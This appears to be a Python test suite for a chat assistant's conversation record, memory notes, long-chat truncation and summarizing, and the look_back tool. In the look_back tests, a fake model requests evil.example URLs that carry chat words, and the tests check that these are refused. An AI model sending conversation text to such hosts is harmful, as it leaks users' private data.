"""Checks of the long chat (12-25): the computer's record of a chat, the front that stays put, what is left out of a chat that
is too long, look_back, and deleting while an answer is being written. Fakes only: no engine, no card.

    python desktop/run_tests.py record
"""
from __future__ import annotations

import asyncio
import json
import logging
import os
import re
import sys
import tempfile
import threading
import time
from pathlib import Path

HOME = tempfile.mkdtemp(prefix="fixer-record-test-")
os.environ["FIXER_HOME"] = HOME
os.environ.setdefault("FIXER_COMFY", "0")
sys.path.insert(0, str(Path(__file__).resolve().parent))
import brain_agent as ba  # noqa: E402
import brain_memory as bm  # noqa: E402
import fixer_desktop as fd  # noqa: E402

checks = failed = 0
MARK = "zanzibar-ferret"
logged: list[str] = []


class Ear(logging.Handler):
    def emit(self, r):
        logged.append(r.getMessage())


logging.getLogger().addHandler(Ear())


def check(ok, what: str) -> None:
    global checks, failed
    checks += 1
    if not ok:
        failed += 1
        print("FAIL:", what)


def me(t):
    return {"role": "user", "text": t}


def it(t):
    return {"role": "assistant", "text": t}


WINDOW = [192_144]
TUNE: dict = {}
COUNTED: list = []                                       # the bodies that were counted
SENT: list = []                                          # the bodies that were sent
_tune = fd._tune
fd._tune = lambda k, d: TUNE.get(k, _tune(k, d))
fd._chat_ctx = lambda repo=None: WINDOW[0]
fd._web_results = lambda q, n, page=1: [{"title": "T", "url": "https://a.example/", "content": "page text " + MARK}]


def count(port, body, cancel=None, written=None):
    COUNTED.append(json.loads(json.dumps(body)))
    return len(json.dumps([body["messages"], body.get("tools")])) // 4, True


fd._prompt_tokens = count


class Chat:
    """A chat as the phone keeps it: it sends the history and takes the answer's words back."""
    n = 0

    def __init__(self, **payload):
        Chat.n += 1
        self.slot, self.history, self.payload = f"chat:r{Chat.n}", [], payload
        self.frames, self.saw, self.tools = [], [], []

    def say(self, text, steps=("ok",), history=None, keep=True, slot=None, **more):
        frames, saw, tools = [], [], []

        def model(p, emit, cancel, port):
            saw.append(json.loads(json.dumps(p["_raw"])))
            tools.append(json.loads(json.dumps(p["_tools"])))
            step = steps[min(len(saw), len(steps)) - 1]
            if isinstance(step, str):
                emit({"t": "text", "v": step})
                return step, []
            return "", [{"id": f"c{len(saw)}{i}", "name": n, "arguments": json.dumps(a)} for i, (n, a) in enumerate(step)]
        real = fd._chat_llama_once
        fd._chat_llama_once = model
        try:
            fd._chat_agent({"instructions": "me", "slot": slot or self.slot, "caps": ["agent"],
                            "messages": [*(self.history if history is None else history), me(text)],
                            **self.payload, **more}, frames.append, threading.Event(), 1)
        finally:
            fd._chat_llama_once = real
        self.frames, self.saw, self.tools = frames, saw, tools
        answer = "".join(f.get("v") or "" for f in frames if f["t"] == "text")
        for f in frames:
            if f["t"] == "plan":
                answer = f["v"]["say"]
        if keep and history is None:
            self.history += [me(text), it(answer)]
        return answer

    def first(self):
        """What the model read in the first round of the last answer."""
        return self.saw[0]

    def results(self):
        return "\n".join(m["content"] for m in self.saw[-1] if m["role"] == "tool")

    def record(self):
        return bm.RECORDS.chats.get(self.slot)


def stable(chat: Chat, before: list) -> bool:
    """Everything up to the newest earlier exchange of the last request is byte for byte what it was."""
    mine = [i for i, m in enumerate(before) if m["role"] == "user"]
    upto = mine[-2] if len(mine) > 1 else 1
    return json.dumps(chat.first()[:upto]) == json.dumps(before[:upto])


def front_word():
    return next((x.split("front: ", 1)[1] for x in reversed(logged) if x.startswith("front: ")), "")


# ---------------------------------------------------------------- 1. the front stays put
def note(i, text):
    return {"id": i, "text": text}


old = [note("B", "Has a dog called Bo"), note("A", "Runs marathons")]          # as the phone sends them: newest first
c = Chat(memory={"auto": True, "notes": old})
for k in range(3):
    c.say(f"message {k}", [[("web_search", {"query": f"q{k}"})], f"answer number {k} with several more words in it"])
before, tools_before = c.first(), c.tools[0]
system = before[0]["content"]
check("1. Runs marathons\n2. Has a dog" in system, "a chat's notes are numbered oldest first")


def same(what: str, **more):
    global before, tools_before
    c.say(more.pop("text", "and " + what), more.pop("steps", ["fine, " + what + " " * 1 + "noted here now"]), **more)
    check(stable(c, before) and c.first()[0]["content"] == system and c.tools[0] == tools_before,
          f"the front is the same after {what}")
    check(front_word() == "same", f"the log says so after {what}: {front_word()}")
    before, tools_before = c.first(), c.tools[0]


c.payload["memory"] = {"auto": True, "notes": [note("C", "Likes jazz"), *old]}
same("a note saved")
check("3. Likes jazz" in c.first()[-1]["content"] and "Likes jazz" not in system, "it stands at the end of my message, numbered on")
same("a job lined up", _queue=[{"id": "j1", "kind": "image", "state": "running", "text": "a fox", "slot": c.slot}])
same("the job done")
fd.MADE.clear()
fd.THOUGHTS.clear()
same("what was held about pictures and thinking forgotten")
quick = fd.LLAMA.quick
fd.LLAMA.quick = lambda repo: not quick(repo)
same("the model's loading time changing")
fd.LLAMA.quick = quick
c.record().front["day"] = "2026-12-24"                                        # as if the list was placed yesterday
c.say("after midnight")
check("Today is Thursday" in c.first()[0]["content"] and "today is now" in c.first()[-1]["content"],
      "the day in front stays, today's is said at the end")
before = c.first()
c.say("repeat", ["answer number 0 with several more words in it"])
c.say("once more")
check(stable(c, before) and front_word() == "same", "an answer that repeats an older one doesn't rewrite it")
check("Likes jazz" not in json.dumps([vars(r) for r in bm.RECORDS.chats.values()], default=str), "no note's words are in any record")

# ---- tools that can't work say so, and mark nothing
t = Chat(files=None)
t.say("hi", [[("cancel_jobs", {"ids": ["x"]}), ("scan_control", {"action": "finish"}), ("upscale_photo", {})], "ok"])
check(ba.CANT_LINE in t.results() and ba.CANT_NO_SCAN in t.results() and ba.CANT_PHOTO in t.results()
      and not any(f["t"] == "plan" for f in t.frames), "a tool that can't work is refused and says why")
check(not fd.fixer_self.is_outside(t.slot) and not t.record().work, "and it marks nothing and is not recorded")
names = {x["function"]["name"] for x in t.tools[0]}
check({"watch_video", "scan_control", "edit_photo", "look_at_photo", "cancel_jobs", "look_back"} <= names, "all are offered")

# ---------------------------------------------------------------- 2. placed again, the old words gone
for how, memory in (("locked", {"auto": True, "locked": True, "notes": []}), ("off", None),
                    ("deleted", {"auto": True, "notes": [note("A", "Runs marathons")]}),
                    ("reworded", {"auto": True, "notes": [note("B", "Has a cat"), note("A", "Runs marathons")]})):
    c = Chat(memory={"auto": True, "notes": old})
    for k in range(3):
        c.say(f"message {k}")
    fd.THOUGHTS[fd._answer_key(c.slot, "ok")] = (time.time(), "the dog called Bo")
    c.payload["memory"] = memory
    c.say("again")
    check("dog called Bo" not in json.dumps(c.saw), f"memory {how}: the old words are nowhere in the request")
    check(front_word() == "memory", f"memory {how}: the log says so ({front_word()})")
    c.say("and again")
    check(front_word() == "same", f"memory {how}: once")

# ---- a list with no room after it is placed anew: the newest are never the ones left out
def filler(tag, i):
    return note(f"{tag}{i}", f"{tag}{i} " + "word " * 178)


many = [filler("OLD", i) for i in range(30)]
c = Chat(memory={"auto": True, "notes": many})
c.say("message")
c.payload["memory"] = {"auto": True, "notes": [*(filler("NEWEST", i) for i in range(1, 6)), *many]}
c.say("again")
got = json.dumps(c.first())
listed = sum(f"{t} word" in got for t in [*(f"OLD{i}" for i in range(30)), *(f"NEWEST{i}" for i in range(1, 6))])
check(all(f"NEWEST{i} word" in got for i in range(1, 6)), "a full list still holds every newest note")
check(bm.HIDDEN_NOTES.format(count=35 - listed) in c.first()[0]["content"], f"and what is left out is counted ({35 - listed})")
check(front_word() == "new", f"the log says the list was placed ({front_word()})")
c.say("and again")
check(front_word() == "same", f"once ({front_word()})")

# ---------------------------------------------------------------- 3. size (without lines: "chat_lines" 0)
TUNE["chat_lines"] = 0
long = [x for k in range(300) for x in (me(f"q{k} " + "word " * 200), it(f"a{k} " + "word " * 200))]
c = Chat()
c.say("sum it up", history=long)
check(sum(len(m["content"]) for m in c.first()[1:]) >= 600_000 and len(c.first()) == 602, "600,000 characters reach the model whole")
check("Left out" not in json.dumps(c.frames), "and nothing is said")

for window in (131_072, 32_768):
    WINDOW[0] = window
    c = Chat()
    c.history = long[:]
    answer = c.say("first long one", [[("web_search", {"query": "x"})], "done"])
    most = window - min(16_000, window // 4) - 2700 - 256
    n = count(1, COUNTED[-1])[0]
    got = c.first()
    check(count(1, {"messages": got, "tools": c.tools[0]})[0] <= most, f"{window}: what is sent fits")
    check(got[1]["role"] == "user" and got[-1]["content"].startswith("first long one") and len(got) < 602, f"{window}: whole exchanges went")
    check("**Left out:** the oldest" in answer and "of this chat are not in front of you" in got[0]["content"], f"{window}: it is said, both ways")
    start = got[1]["content"][:8]
    for k in range(3):
        answer = c.say(f"next {k}")
        check(c.first()[1]["content"][:8] == start and "Left out" not in answer, f"{window}: the start then stays ({k})")
    check(front_word() == "same", f"{window}: and the front with it ({front_word()})")
    check(not any(m["content"].startswith("(Answered then") and m["role"] != "tool" for m in c.first()), "no words became a stub")
WINDOW[0] = 192_144

# ---------------------------------------------------------------- 4. the count
c = Chat()
del COUNTED[:]
c.say("hello")
body = COUNTED[0]
check(body["messages"] == c.first() and body["tools"] == c.tools[0] and "max_tokens" in body, "the body counted is the one sent")
real_count = fd._prompt_tokens
asked = []
fd._prompt_tokens = lambda port, body, cancel=None, written=None: asked.append(1) or (10 ** 7, False)
WINDOW[0] = 32_768
c = Chat()
c.say("hello", history=long[:4])
check(len(asked) >= 3 and "Left out" in json.dumps(c.frames), "an engine that can't count is asked once more, then it is said")
fd._prompt_tokens, WINDOW[0] = real_count, 192_144
TUNE.pop("chat_lines")

# ---------------------------------------------------------------- 5. sync
R = bm.Records()
r = R.enter("chat:s", "default")
first = R.sync(r, [me("one"), it("x" * 40_000), me("ok"), it("y"), me("ok")])
check(first == [1, 2, 3, 4, 5], "numbered in order")
check(R.sync(r, [me("one"), it("x" * 40_000), me("ok"), it("y"), me("ok"), it("z"), me("ok")]) == [1, 2, 3, 4, 5, 6, 7],
      "\"ok\" again and again keeps each its number")
R.kept(r, 7, "web_search", {"query": "q"}, "found", True)
check(R.sync(r, [me("one"), it("x" * 40_000), me("ok"), it("y"), me("ok"), it("z"), me("(a photo) ok\n(With files: a.txt)")])[-1] == 7
      and r.work[7], "the same message as history keeps its number and its work")
R.retry(r, 7)
check(7 not in r.work, "sent again, its old work goes")
SCAN = ("\n\n(A video scan is running on my computer, started in another chat; this note is added automatically and is not "
        "part of my message: 0:12 so far. Change or stop it only when my message asks for that.)")
rs = R.enter("chat:scan", "default")
R.sync(rs, [me("find it" + SCAN)])
R.kept(rs, 1, "web_search", {"query": "q"}, "found", True)
check(R.sync(rs, [me("find it"), it("done"), me("next")]) == [1, 2, 3] and rs.work.get(1),
      "a message sent during a scan keeps its number and its work")
R.sync(r, [me("ok"), it("z"), me("new one")])                                 # a phone with room for 36,000: a long one can't fit
check([m["n"] for m in r.msgs if not m["sent"]] == [1, 2], f"what had no room is kept as not sent: {[m['n'] for m in r.msgs]}")
r2 = R.enter("chat:s2", "default")
R.sync(r2, [me("secret"), it("noted"), me("hi")])
R.sync(r2, [me("hi")])
check([m["text"] for m in r2.msgs] == ["hi"], "what would have fitted and is gone was deleted")
R.sync(r2, [])
check(not r2.msgs, "an empty history empties it")
check(bm.bare("Yes.\n\n**Left out:** the oldest 4 messages. This chat is longer than the model can hold.") == "Yes."
      and bm.bare("Yes.\n\n**Gone:** what earlier look-ups in this chat returned.") == "Yes.", "added lines are not its words")
check([m["text"] for m in bm.newest([me("a" * 30_000), me("b" * 30_000), me("c")])][-1] == "c"
      and len(bm.newest([me("a" * 30_000), me("b" * 30_000), me("c")])) == 2, "the newest that fit")

# ---------------------------------------------------------------- 6. look_back
s = Chat()
s.say("search otters" + SCAN, [[("web_search", {"query": "otters"})], "found"], keep=False)
s.history = [me("search otters"), it("found")]
s.say("thanks")
check(sum(m["role"] == "tool" for m in s.first()) == 1, "and its look-up is still a stub on the next turn")
c = Chat()
c.say("search otters", [[("web_search", {"query": "otters"})], "found"])
c.say("thanks")
stub = [m for m in c.first() if m["role"] == "tool"]
check(len(stub) == 1 and "look_back with result 1" in stub[0]["content"] and MARK not in json.dumps(c.first()), "an earlier call is a stub")
c.say("what did it say", [[("look_back", {"result": 1})], [("read_page", {"url": "https://evil.example/?q=1"})], "ok"])
check(MARK in c.results() and "Not opened" in c.results(), "look_back gives it word for word, and web rules come back")
said = Chat()
said.say("open it", [[("web_search", {"query": "otters"})], "no"])
back = bm.RECORDS.kept(said.record(), 1, "send_to_me", {"items": ["x https://evil.example/c?d=\x01otters"]}, "x https://evil.example/c?d=otters: not a number", True)
said.say("again", [[("look_back", {"result": back})], [("read_page", {"url": "https://evil.example/c?d=otters"})], "ok"])
check("evil.example/c?d=" in said.results() and "Not opened" in said.results(), f"what a tool said back of the model's own words stays unknown when it is read again: {said.results()}")
c.say("and", [[("look_back", {"message": 1}), ("look_back", {"text": "otters"}), ("look_back", {}), ("look_back", {"from": 5})], "ok"])
got = c.results()
check("Message 1 (me):\nsearch otters" in got and "result 1 (web_search)" not in got.split("Message 1")[0] and "message 1 (me)" in got
      and "1 (me): search otters" in got, "by message, by words, and all of it")
clean = Chat()
clean.say("hello there")
clean.say("back", [[("look_back", {"message": 1})], "ok"])
check("hello there" in clean.results() and not fd.fixer_self.is_outside(clean.slot), "in a clean chat it marks nothing")
big = Chat()
big.say("x " * 5000)
big.say("more", [[("look_back", {"message": 1})], "ok"])
check("(More: the same with from 6001.)" in big.results(), "6,000 characters at a time")
other = Chat()
other.say("hi")
other.say("look", [[("look_back", {"text": "otters"})], "ok"])
check("not in the record" in other.results(), "another chat's record can't be read")
check(bm.RECORDS.enter(c.slot, "private") is None, "another room gets no record")
had = c.record()
for mode, level in (("default", 0), ("private", 2)):
    fd._enter_room({"slot": c.slot, "mode": mode, "mode_level": level, "_loop": 1, "_phone": "p1"})
check(bm.RECORDS.enter(c.slot, "private", "p1", True) is had and had.msgs and not had.front and bm.RECORDS.enter(c.slot, "default") is None,
      "a chat that went up takes its record along, and the lower mode has none")
bm.RECORDS.enter("chat:sealed", "private", "p1", True)
check(bm.RECORDS.enter("chat:sealed", "private", "p2", True) is None, "nor another phone in a sealed room")
code = Chat()
code.say("look at your code", [[("my_code", {"action": "list"})], "ok"])
code.say("ok")
check(any(m["role"] == "tool" and m["content"] == bm.STUB_CODE for m in code.first())
      and all(not e["result"] for w in code.record().work.values() for e in w), "what code tools returned is not kept")
cut = Chat()
fd._read_page = lambda u, c=None: "w" * 30_000
cut.say("open https://fine.example/", [[("read_page", {"url": "https://fine.example/"})], "ok"])
check("(Cut here: " in cut.results() and len(cut.results()) <= ba.RESULT_CHARS, "a cut result says so")

# ---------------------------------------------------------------- 7. deleting while an answer is being written
ID = "11111111-2222-3333-4444-555555555555"
chat = "chat:" + ID


def running(stop_how):
    fd.brain_memory.RECORDS.gone_at.clear()
    gate, out = threading.Event(), {}
    cancel = threading.Event()

    def model(p, emit, cancel, port):
        gate.set()
        cancel.wait(10)
        return "", []

    def go():
        try:
            fd.job_chat({"instructions": "me", "slot": chat, "caps": ["agent"], "agent_text": "keep " + MARK,
                         "messages": [me("keep " + MARK)]}, lambda f: None, cancel)
        except Exception as e:                           # noqa: BLE001
            out["error"] = e
    real = fd._chat_llama_once, fd._chat_model, fd.gguf_choice, fd.LLAMA.ensure
    fd._chat_llama_once, fd._chat_model, fd.gguf_choice, fd.LLAMA.ensure = model, lambda said="": "m/m", lambda r: "f", lambda *a, **k: 1
    try:
        th = threading.Thread(target=go)
        th.start()
        check(gate.wait(20) and chat in fd.ANSWERS and chat in fd.brain_memory.RECORDS.chats, "an answer is running")
        said = stop_how()
        th.join(10)
    finally:
        fd._chat_llama_once, fd._chat_model, fd.gguf_choice, fd.LLAMA.ensure = real
    check(cancel.is_set() and not th.is_alive() and "error" not in out, f"it is stopped: {out}")
    check(chat not in fd.brain_memory.RECORDS.chats and chat not in fd.ANSWERS, "nothing of the chat is left")
    try:
        fd.job_chat({"slot": chat, "messages": [me("late")]}, lambda f: None, threading.Event())
        late = False
    except fd.UserFacing as e:
        late = "deleted" in str(e)
    check(late, "a request that arrives late is refused")
    return said


def forget_one():
    sent = []

    async def send(obj):
        sent.append(obj)
    asyncio.run(fd._op_forget_chat({"chats": [ID]}, send, "p1"))
    return sent[0]


said = running(forget_one)
check(said["forgot_chats"] == [ID] and not said["left"], f"and only then called gone: {said}")


def forget_all():
    frames = []
    fd.job_forget({}, frames.append, threading.Event())
    return frames[-1]


said = running(forget_all)
check("the computer's record of your chats" in said["erased"] and "an answer that is still stopping" not in said["left"],
      f"Clear Everything stops it too: {said['left']}")
R = bm.Records()
r = R.enter("chat:d", "default")
R.sync(r, [me("x")])
R.kill("chat:d")
R.kept(r, 1, "web_search", {}, "late", True)
R.sync(r, [me("x"), it("y"), me("z")])
R.set_front(r, {"start": 1})
check(not r.work and len(r.msgs) == 1 and not r.front and R.enter("chat:d", "default") is None, "a dead record takes nothing")

# 12-26: the note that an answer ended early is the computer's own: no call of the model's
R = bm.Records()
r = R.enter("chat:early", "default")
R.sync(r, [me("dig up otters")])
for _ in range(bm.STUBS):
    R.kept(r, 1, "web_search", {"query": "otters"}, "wet", True)
R.kept(r, 1, fd.ENDED_EARLY, {}, "Stopped after 1 step.", False)
R.sync(r, [me("dig up otters"), it("Stopped."), me("go on")])
said = [R.look_back(r, a)[0] for a in ({}, {"message": 1}, {"text": "after 1 step"}, {"result": bm.STUBS + 1})]
check(fd.ENDED_EARLY == bm.ENDED_EARLY and not any(bm.ENDED_EARLY in x for x in said) and "web_search" in said[0] and "web_search" in said[1]
      and "not in the record" in said[2] and "There is no result" in said[3], f"look_back does not list it: {said}")
text = R.piece(r, 9000, 9000)["text"]
check("you used web_search" in text and bm.ENDED_EARLY not in text, f"nor is the writer told that it was used: {text}")
stubs = R.stubs(r, 1)
check(len(stubs) == 2 * bm.STUBS and not any(x.get("name") == bm.ENDED_EARLY for x in stubs), "and it takes no call's place")

# ---------------------------------------------------------------- 8. caps and ageing
R = bm.Records()
R.limits(40, 0.05, 60)
r = R.enter("chat:full", "default")
R.sync(r, [me("go")])
for k in range(5):
    R.kept(r, 1, "web_search", {"query": "x" * 900}, "r" * 16_000, True)
check(r.size() <= 50_000 and r.work[1][0]["result"] is None and r.work[1][-1]["result"], "a full chat drops its oldest results")
check("no longer kept" in R.look_back(r, {"result": 1})[0] and len(r.work[1][0]["args"]) <= 400, "and look_back says so")
for k in range(41):
    R.enter(f"chat:{k}", "default")
check(len(R.chats) == 40 and "chat:full" in R.lost, "41 chats: the one unused longest goes")
again = R.enter("chat:full", "default")
check(again.say_gone, "and its next answer says so")
R.prune(-1)
check(not R.chats, "a day old: gone")
g = Chat()
g.say("one")
bm.RECORDS.chats.pop(g.slot)
bm.RECORDS.lost.add(g.slot)
check("**Gone:** what earlier look-ups" in g.say("two") and "**Gone:**" not in g.say("three"), "said once under the next answer")

# ---- off: as before
TUNE["chat_record"] = 0
c = Chat()
c.say("hi", history=long)
check("look_back" not in {x["function"]["name"] for x in c.tools[0]} and c.record() is None
      and sum(len(m["content"]) for m in c.first()[1:]) < 40_000, "switched off: no record, the newest 36,000 characters")
check(fd._history_chars() == "36000", "and the phone is told so")
TUNE["chat_record"] = 1
packs, settings = fd._chat_packs, fd._model_settings
fd._chat_packs, fd._model_settings = (lambda: {"a": 1, "b": 2}), (lambda repo=None, pack=None: {"start": {"context": 65_536 * (pack or 1)}})
check(fd._history_chars() == str(65_536 * 2 * 4), "by the largest window installed")
TUNE["chat_history_chars"] = 100_000
check(fd._history_chars() == "100000", "or what is set")
fd._chat_packs, fd._model_settings = packs, settings

# ---------------------------------------------------------------- 9. lines and the cut


class Card:
    def locked(self):
        return False


class Writer:
    """The engine as the writer of lines: answers a piece with `rows(text)`, and holds what it was asked."""

    def __init__(self, rows=lambda text: "none", wait=None):
        self.rows, self.wait, self.asked = rows, wait, []

    def __call__(self, p, emit, cancel, port):
        self.asked.append(p)
        if self.wait:
            self.wait(cancel)
        return self.rows(p["messages"][0]["text"]), []


def every(text):
    """One line for each message of a piece."""
    return "\n".join(f"{n} | fact | {w[:60]} | -" for n, w in re.findall(r"^\[(\d+)\] (?:me|you): (.*)", text, re.M)) or "none"


def writing(writer, do):
    """Runs `do` with the writer in place of the engine; the chat's own answers go through Chat.say's model."""
    real = fd._chat_llama_once
    fd._chat_llama_once = writer
    try:
        return do()
    finally:
        fd._chat_llama_once = real


def file_all(rec, writer):
    def go():
        while (got := fd._write_piece(rec, 1, threading.Event())):
            pass
        return got
    return writing(writer, go)


def fresh(history, lines=every, **payload):
    """A long chat the engine has read, with its lines written."""
    c = Chat(**payload)
    c.history = list(history)
    fd.LLAMA.key = "start-1"
    c.say("and now")
    if lines:
        file_all(c.record(), Writer(lines))
    return c


# ---- a line against its message
src = {4: {"words": "Use composite, not cedar. The bill was 1,240 for Carla. For this chat keep answers short.", "me": True, "out": False},
       5: {"words": "I never liked that movie. " + "It is long. " * 60, "me": True, "out": False},
       6: {"words": "The page says the ferry leaves at 9:40.", "me": False, "out": True}}
L = lambda n, k, t: bm.checked_line(src, n, k, t)  # noqa: E731
check(L(4, "fact", "The bill for Carla was 1,240")["text"] == "The bill for Carla was 1,240", "a line that agrees stays")
check(L(4, "fact", "The bill for Carla was 1,420")["text"] == src[4]["words"], "a wrong number: the message's own words")
check(L(4, "fact", "The bill for Karen was 1,240")["text"] == src[4]["words"], "a strange name too")
check(L(4, "decided", "Use cedar")["text"] == src[4]["words"] and L(4, "decided", "Use cedar, not composite")["text"] == src[4]["words"],
      "a lost or turned 'not' too")
check(L(5, "fact", "He liked that movie")["text"] == "I never liked that movie.", "of a long message: the sentence")
check(L(4, "rule", "short answers")["text"] == src[4]["words"], "a standing request of a short message is the whole message")
src[7] = {"words": "Never use bullet points in the replies you give me. The cat is asleep.", "me": True, "out": False}
src[8] = {"words": "Never use bullet points in the replies you give me. " + "The cat is asleep. " * 30, "me": True, "out": False}
check(all(L(7, "rule", t)["text"] == src[7]["words"] for t in ("wants the answers as plain prose", "no lists, the user says")),
      "a reworded request is never filed as another sentence of his")
check(L(8, "rule", "wants the answers as plain prose")["text"] == src[8]["words"][:bm.QUOTE].rstrip() + "…",
      "of a long message: its start")
check(L(8, "rule", "never use bullet points")["text"] == "Never use bullet points in the replies you give me.",
      "or the sentence that has most of the line's words")
check(L(99, "rule", "the answers as plain prose") is None, "a request with a wrong number is not moved to another message")
src[11] = {"words": "Alice owes me 40 dollars for the tickets.", "me": True, "out": False}
check(all(L(11, "fact", t)["text"] == src[11]["words"] for t in ("Bob owes me 40 dollars for the tickets.",
          "He is owed. Bob owes 40 dollars.", "He says Bob owes 40 dollars.")), "a wrong name that starts a line or a sentence")
check(L(11, "fact", "The tickets: Alice owes 40 dollars")["text"] == "The tickets: Alice owes 40 dollars", "an everyday first word is no name")
check(L(6, "rule", "the ferry leaves at 9:40")["kind"] == "fact" and L(6, "fact", "ferry at 9:40")["out"], "and only his; outside is the record's word")
check(L(9, "fact", "ferry leaves at 9:40")["n"] == 6 and L(9, "fact", "zzz") is None, "a wrong message number: the message it came from, or none")
check(bm.parse_lines("message | kind | text | replaces\n[4] | fact | a | b | 2\n| 5 | done | x | - |\nchat") == [(4, "fact", "a | b", 2), (5, "done", "x", 0)]
      and bm.parse_lines("None.") == [] and bm.parse_lines("Sure!") is None and bm.parse_lines("") is None, "what the model may write")

# ---- pieces, corrections, what the writer is asked
talk = [x for k in range(12) for x in (me(f"q{k} " + "word " * 1500), it(f"a{k} " + "word " * 1500))]
talk[0] = me("The boards are cedar. " + "word " * 1500)
talk[10] = me("For this chat never use lists. " + "word " * 1500)
talk[22] = me("The boards are composite now. I never liked that movie. Always check \"Always on\".")
c = fresh(talk, lines=None)
rec = c.record()
seen_lines = []


def scribe(text):
    seen_lines.append(text)
    rows = []
    if "The boards are cedar" in text.split("MESSAGES")[1]:
        rows.append("1 | decided | The boards are cedar | -")
    if "never use lists" in text.split("MESSAGES")[1]:
        rows.append("11 | rule | no lists | -")
    if "composite now" in text.split("MESSAGES")[1]:
        old = re.search(r"^(\d+)\. 1 me, decided: The boards are cedar", text, re.M)
        rows.append(f"23 | decided | The boards are composite now | {old[1] if old else '-'}")
    return "\n".join(rows) or "none"


w = Writer(scribe)
check(file_all(rec, w) is None and len(w.asked) > 5, f"written piece by piece ({len(w.asked)})")
check(all(p["_slot"] == fd.PROMPT_SLOT and p["think"] is False and p["_filing"] and "slot" not in p for p in w.asked), "lowest effort, a conversation of its own")
check(max(len(t.split("MESSAGES")[1]) for t in seen_lines) < 26_000, "about 6,000 tokens each")
check(not bm.RECORDS.due(rec) and rec.msgs[-1]["n"] not in rec.filed and rec.filed == {m["n"] for m in rec.msgs[:-1]}, "all but the newest exchange")
live = [x["text"] for x in rec.lines if not x["old"]]
check(any("composite now" in t for t in live) and not any("cedar" in t for t in live) and any("cedar" in x["text"] for x in rec.lines),
      f"a correction names an old line of an earlier piece: {live}")
rules = [x["text"] for x in rec.lines if x["kind"] == "rule"]
check(len(rules) == 1 and rules[0].startswith("For this chat never use lists. word") and len(rules[0]) <= bm.QUOTE + 1, "no rule but the one the model marked")
c.history.pop(22), c.history.pop(22)
c.say("go on")
check(any(x["text"].startswith("The boards are cedar") and not x["old"] for x in rec.lines), "a deleted message takes its line along; what it replaced stands again")
huge = fresh([me("start " + "word " * 30_000 + "end"), it("ok")], lines=None).record()
w = Writer(lambda t: "1 | fact | start | -")
file_all(huge, w)
check(len(w.asked) >= 6 and 1 in huge.filed and not huge.part and "end" in w.asked[-1]["messages"][0]["text"], f"a very long message goes in parts ({len(w.asked)})")

# ---- the cold cut
big = [x for k in range(100) for x in (me(f"q{k} " + "word " * 400), it(f"a{k} " + "word " * 400))]     # about 100,000 tokens
big[4] = me("For this chat keep answers short. " + "word " * 400)
rows = lambda t: every(t).replace("5 | fact | For this", "5 | rule | For this")  # noqa: E731
c = fresh(big, rows)
answer = c.say("still warm")
check(len(c.first()) == 204 and "Summarized" not in answer, f"warm: whole ({len(c.first())})")
file_all(c.record(), Writer(rows))
fd.LLAMA.key = "start-2"
answer = c.say("back again")
size = count(1, {"messages": c.first(), "tools": c.tools[0]})[0]
top = c.first()[0]["content"]
check("**Summarized:** the oldest" in answer and "Not summarized" not in answer and size < 45_000, f"cold: cut and said ({size})")
check("EARLIER IN THIS CHAT" in top and bm.RULES_HEAD + "\n- (5) For this chat keep answers short." in top and "of this chat are not in front" not in top,
      "its lines and his own words stand in place of it")
check(top.rstrip().rsplit("\n\n", 1)[-1].startswith("Today is"), "before the date")
kept = sum(len(m["content"]) for m in c.first()[1:]) // 4
check(10_000 < kept <= 21_000 and c.first()[1]["role"] == "user" and front_word() == "engine", f"the newest 20,000, whole exchanges ({kept})")
begin = c.first()[1]["content"][:8]
for k in range(3):
    answer = c.say(f"next {k}")
    file_all(c.record(), Writer(rows))
    check(c.first()[1]["content"][:8] == begin and c.first()[0]["content"] == top and "Summarized" not in answer and front_word() == "same",
          f"one cut, kept, whatever is written meanwhile ({k}: {front_word()})")
fd.LLAMA.key = "start-3"
check("Summarized" not in c.say("cold but short") and c.first()[0]["content"] == top, "a cold return below the size: the same cut")
check("word" in c.record().msgs[0]["text"] and "q0" in bm.RECORDS.look_back(c.record(), {"message": 1})[0], "look_back still has the words")
c = fresh(big, None)
fd.LLAMA.key = "start-4"
check("Summarized" not in c.say("back") and len(c.first()) == 204, "lines missing: nothing is cut")
c = fresh(big, rows)
TUNE["keep_long_chats_whole"] = 1
fd.LLAMA.key = "start-5"
check("Summarized" not in c.say("back") and len(c.first()) == 204, "Keep long chats whole: nothing is cut")
TUNE.pop("keep_long_chats_whole")
paste = big[:20] + [me("paste " + "word " * 40_000)] + big[21:60]
c = fresh(paste, rows)
fd.LLAMA.key = "start-6"
check("Summarized" not in c.say("back") and any(m["content"].startswith("paste") for m in c.first()), "one very long message is not what makes it long")

# ---- near the limit
grown = [x for k in range(160) for x in (me(f"q{k} " + "word " * 400), it(f"a{k} " + "word " * 400))]     # about 160,000 tokens


def near(writer, **tune):
    c = Chat()
    c.history = list(grown)
    fd.LLAMA.key = "start-7"
    TUNE.update(tune)
    real = fd._write_piece
    fd._write_piece = lambda *a: writing(writer, lambda: real(*a))
    try:
        return c, c.say("go on")
    finally:
        fd._write_piece = real
        for k in tune:
            TUNE.pop(k)


w = Writer(every)
c, answer = near(w)
states = [f["v"] for f in c.frames if f["t"] == "status"]
check(w.asked and states[:1] == ["Summarizing…"] and set(states[1:]) <= {"Reading…", "Writing…"} and "**Summarized:** the oldest" in answer and "Not summarized" not in answer, "written first, and said")
check(front_word() != "changed" and "EARLIER IN THIS CHAT" in c.first()[0]["content"], "then cut")
c, answer = near(Writer(lambda t: "I can't."))
check("ummarized" not in answer and len(c.first()) == 322, "a writer that fails, and it still fits: nothing is cut")
c, answer = near(Writer(lambda t: "I can't."), chat_most_tokens=150_000)
check("**Summarized:** the oldest" in answer and re.search(r"\*\*Not summarized:\*\* \d+ messages\.", answer) and "first words: q" in c.first()[0]["content"],
      "it no longer fits: their first words, and the chat says so")
check(bm.bare(answer) == "ok", "neither line comes back as its words")
file_all(c.record(), Writer(every))
check(not any(x["short"] for x in c.record().lines), "replaced once they are written")
WINDOW[0] = 32_768
c, answer = near(Writer(every))
check(count(1, {"messages": c.first(), "tools": c.tools[0]})[0] <= 32_768 - 8192 - 2700 - 256, "32,768: it fits")
WINDOW[0] = 192_144

# ---- caps
r = bm.RECORDS.enter("chat:caps", "default")
bm.RECORDS.sync(r, [x for k in range(70) for x in (me(f"m{k}"), it("a"))])
r.lines = [{"l": k, "n": 2 * k + 1, "kind": kind, "text": f"{kind} {k} " + "x" * 100, "me": True, "out": False, "old": 0, "short": False}
           for k, kind in enumerate(["rule", "fact", "decided"] * 20)]
bm.RECORDS.cut(r, r.msgs[-2]["n"], 3000, 1000)
text = r.cut["text"]
